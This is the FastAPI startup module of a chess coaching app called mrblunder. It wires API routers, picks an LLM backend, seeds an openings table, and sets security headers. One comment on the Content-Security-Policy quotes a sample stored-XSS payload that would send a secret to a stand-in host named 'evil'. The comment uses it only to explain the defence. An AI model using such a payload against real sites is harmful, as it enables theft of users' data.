import logging
from contextlib import asynccontextmanager
from pathlib import Path

from fastapi import FastAPI
from fastapi.responses import FileResponse
from fastapi.staticfiles import StaticFiles
from starlette.responses import Response


class NoCacheStaticFiles(StaticFiles):
    """StaticFiles that disables browser caching.

    Dev convenience: editing CSS/JS in `frontend/` is picked up on the next
    request instead of being shadowed by a stale browser cache entry.
    """

    async def get_response(self, path: str, scope) -> Response:
        response = await super().get_response(path, scope)
        response.headers["Cache-Control"] = "no-cache, no-store, must-revalidate"
        response.headers["Pragma"] = "no-cache"
        response.headers["Expires"] = "0"
        return response

from mrblunder.api.analysis import router as analysis_router
from mrblunder.api.app_settings import LLM_SETTING_KEY, router as app_settings_router
from mrblunder.api.catalog import router as catalog_router
from mrblunder.api.coach import router as coach_router
from mrblunder.api.collections import router as collections_router
from mrblunder.api.explore import router as explore_router
from mrblunder.api.games import router as games_router
from mrblunder.api.games import set_llm
from mrblunder.api.ingest import router as ingest_router
from mrblunder.api.openings import router as openings_router
from mrblunder.api.packs import router as packs_router
from mrblunder.api.profile import router as profile_router
from mrblunder.api.puzzles import router as puzzles_router
from mrblunder.api.repertoire import router as repertoire_router
from mrblunder.api.search import router as search_router
from mrblunder.api.training import router as training_router
from mrblunder.coach import OllamaClient, make_llm_client
from mrblunder.config import settings
from mrblunder.db import SessionLocal
from mrblunder.db.bootstrap import ensure_schema
from mrblunder.db.models import AppSetting, Opening
from mrblunder.openings.loader import load_openings_tsvs
from mrblunder.orchestrator import session as session_module

logger = logging.getLogger(__name__)

def _resolve_frontend_dir() -> Path:
    """Find the static frontend tree.

    Two layouts: dev (source checkout) puts files at `<repo>/frontend`;
    the PyInstaller bundle re-extracts them under `sys._MEIPASS/frontend`.
    `mrblunder.desktop.paths.frontend_dir` handles both cases without
    pulling in pywebview, so we can use it here even from the Docker
    image (where pywebview isn't installed).
    """
    try:
        from mrblunder.desktop.paths import frontend_dir
        return frontend_dir()
    except Exception:
        return Path(__file__).resolve().parents[2] / "frontend"


FRONTEND_DIR = _resolve_frontend_dir()


def _wire_llm() -> None:
    """Pick the coach LLM backend at startup.

    Resolution order:
      1. app_settings.llm row in Postgres (set by /api/settings/llm) →
         use that provider/key/model. Most users want this.
      2. Local Ollama at settings.ollama_url. Default for fresh installs.
      3. MockLLMClient (already pre-wired) so the app stays usable even
         offline and unconfigured.
    """
    db = SessionLocal()
    try:
        row = db.get(AppSetting, LLM_SETTING_KEY)
    finally:
        db.close()

    if row is not None:
        cfg = dict(row.value or {})
        provider = cfg.get("provider")
        try:
            client = make_llm_client(
                provider,
                api_key=cfg.get("api_key"),
                model=cfg.get("model"),
                ollama_base_url=settings.ollama_url,
            )
            set_llm(client)
            logger.info(
                "coach LLM ready from app_settings: provider=%s model=%s",
                provider, client.model_name,
            )
            return
        except Exception as exc:
            logger.warning(
                "configured LLM (%s) failed to start (%s) — falling back to Ollama.",
                provider, exc,
            )

    try:
        client = OllamaClient(
            base_url=settings.ollama_url, model=settings.ollama_model
        )
        client.health_check()
        set_llm(client)
        logger.info(
            "coach LLM ready: model=%s base_url=%s",
            client.model_name,
            client.base_url,
        )
    except Exception as exc:
        logger.warning(
            "Ollama unreachable (%s) — keeping MockLLMClient. "
            "Reviews will still work but produce stub output.",
            exc,
        )


def _ensure_openings_book() -> None:
    """Populate the openings reference table on first boot if empty.

    Without this, ECO classification silently no-ops — every imported
    game stays unclassified, even though the TSV book and loader are
    both shipped with the app. Idempotent: skipped once the table has
    rows. Non-fatal: if the TSVs are missing (e.g. broken bundle) the
    app still starts.
    """
    db = SessionLocal()
    try:
        if db.query(Opening).first() is not None:
            return
        n = load_openings_tsvs(db)
        logger.info("openings book populated on first boot: %d entries", n)
    except FileNotFoundError as exc:
        logger.warning(
            "openings TSV bundle missing (%s) — ECO classification disabled. "
            "Run `python -m mrblunder.openings load` to fix.",
            exc,
        )
    except Exception:
        logger.exception("openings book bootstrap failed — continuing without it.")
    finally:
        db.close()


@asynccontextmanager
async def lifespan(app: FastAPI):
    # Bring SQLite installs up to schema on first boot. Postgres
    # installs are already migrated by the Docker entrypoint and this
    # call is a no-op for them.
    ensure_schema()
    _ensure_openings_book()
    _wire_llm()
    yield
    session_module.shutdown_all()
    # Close pooled analysis engines (Stockfish/Maia/Leela) cleanly.
    # Idempotent — safe even if no engine was ever spawned.
    from mrblunder.engines.pool import shutdown_all as engine_pool_shutdown
    engine_pool_shutdown()


app = FastAPI(title="mrblunder", version="0.1.0", lifespan=lifespan)


# Content-Security-Policy: defence-in-depth for the stored-XSS surface in
# imported PGN headers (opening_name, opponent_type, move comments — see
# games.js / review.js escapeHtml call sites). Even if escapeHtml gets
# forgotten somewhere, a crafted `<img src=x onerror=fetch('http://evil/'+secret)>`
# payload can't reach an off-origin host because img-src and connect-src
# are pinned to 'self'.
#
# Origins allowed beyond 'self' are exactly the CDN deps the frontend
# already pulls (see app-shell.html). If a future commit removes one,
# tighten this list too.
#
#   script-src  https://esm.sh             — preact, chessground, chess.js ES modules
#               'sha256-Le0JoBu…'          — inline <script type="importmap"> in app-shell.html.
#                                            Importmaps MUST be inline (the external-importmap
#                                            proposal has spotty browser support), so we pin
#                                            its content hash instead of weakening script-src
#                                            to 'unsafe-inline'. Recompute via
#                                            `python -c "import hashlib,base64,re;
#                                             c=re.search(r'<script type=\"importmap\">(.*?)</script>',
#                                                 open('frontend/app-shell.html').read(), re.S).group(1);
#                                             print(base64.b64encode(hashlib.sha256(c.encode()).digest()).decode())"`
#                                            and update both halves when the importmap changes.
#   style-src   https://unpkg.com          — chessground base CSS
#               https://fonts.googleapis.com — Google Fonts CSS
#               'unsafe-inline'            — chessground sets piece transforms via inline style attrs at runtime
#   font-src    https://fonts.gstatic.com  — actual font files
_CSP = (
    "default-src 'self'; "
    "script-src 'self' https://esm.sh "
    "'sha256-Le0JoBusSt8UUBaGbTIQiU6N1vNwK8AiYLoHZjsgLuQ='; "
    "style-src 'self' 'unsafe-inline' https://unpkg.com https://fonts.googleapis.com; "
    "font-src 'self' data: https://fonts.gstatic.com; "
    "img-src 'self' data:; "
    "connect-src 'self'; "
    "form-action 'self'; "
    "frame-ancestors 'none'; "
    "base-uri 'self'"
)


@app.middleware("http")
async def _security_headers(request, call_next):
    response = await call_next(request)
    response.headers.setdefault("Content-Security-Policy", _CSP)
    response.headers.setdefault("X-Frame-Options", "DENY")
    response.headers.setdefault("X-Content-Type-Options", "nosniff")
    response.headers.setdefault("Referrer-Policy", "no-referrer")
    return response


app.include_router(games_router, prefix="/api/games", tags=["games"])
app.include_router(profile_router, prefix="/api/profile", tags=["profile"])
app.include_router(ingest_router, prefix="/api/ingest", tags=["ingest"])
app.include_router(explore_router, prefix="/api/explore", tags=["explore"])
app.include_router(training_router, prefix="/api/training", tags=["training"])
app.include_router(puzzles_router, prefix="/api/puzzles", tags=["puzzles"])
app.include_router(coach_router, prefix="/api/coach", tags=["coach"])
app.include_router(app_settings_router, prefix="/api/settings", tags=["settings"])
app.include_router(openings_router, prefix="/api/openings", tags=["openings"])
app.include_router(collections_router, prefix="/api/collections", tags=["collections"])
app.include_router(packs_router, prefix="/api/packs", tags=["packs"])
app.include_router(analysis_router, prefix="/api/analysis", tags=["analysis"])
app.include_router(search_router, prefix="/api/search", tags=["search"])
app.include_router(catalog_router, prefix="/api/catalog", tags=["catalog"])
app.include_router(repertoire_router, prefix="/api/repertoires", tags=["repertoire"])


@app.get("/", include_in_schema=False)
def index() -> FileResponse:
    return FileResponse(FRONTEND_DIR / "index.html")


@app.get("/app", include_in_schema=False)
def app_shell() -> FileResponse:
    """New SPA shell with tab manager. Legacy per-page routes still work
    for backward compatibility and deep-linking."""
    return FileResponse(FRONTEND_DIR / "app-shell.html")


@app.get("/profile", include_in_schema=False)
def profile_page() -> FileResponse:
    return FileResponse(FRONTEND_DIR / "profile.html")


@app.get("/games", include_in_schema=False)
def games_page() -> FileResponse:
    return FileResponse(FRONTEND_DIR / "games.html")


@app.get("/games/{game_id}", include_in_schema=False)
def game_review_page(game_id: str) -> FileResponse:
    return FileResponse(FRONTEND_DIR / "review.html")


@app.get("/explore", include_in_schema=False)
def explore_page() -> FileResponse:
    return FileResponse(FRONTEND_DIR / "explore.html")


@app.get("/train", include_in_schema=False)
def train_page() -> FileResponse:
    return FileResponse(FRONTEND_DIR / "train.html")


@app.get("/puzzles", include_in_schema=False)
def puzzles_page() -> FileResponse:
    return FileResponse(FRONTEND_DIR / "puzzles.html")


@app.get("/settings", include_in_schema=False)
def settings_page() -> FileResponse:
    return FileResponse(FRONTEND_DIR / "settings.html")


@app.get("/openings", include_in_schema=False)
def openings_page() -> FileResponse:
    return FileResponse(FRONTEND_DIR / "openings.html")


@app.get("/search", include_in_schema=False)
def search_page() -> FileResponse:
    return FileResponse(FRONTEND_DIR / "search.html")


app.mount("/static", NoCacheStaticFiles(directory=FRONTEND_DIR), name="static")
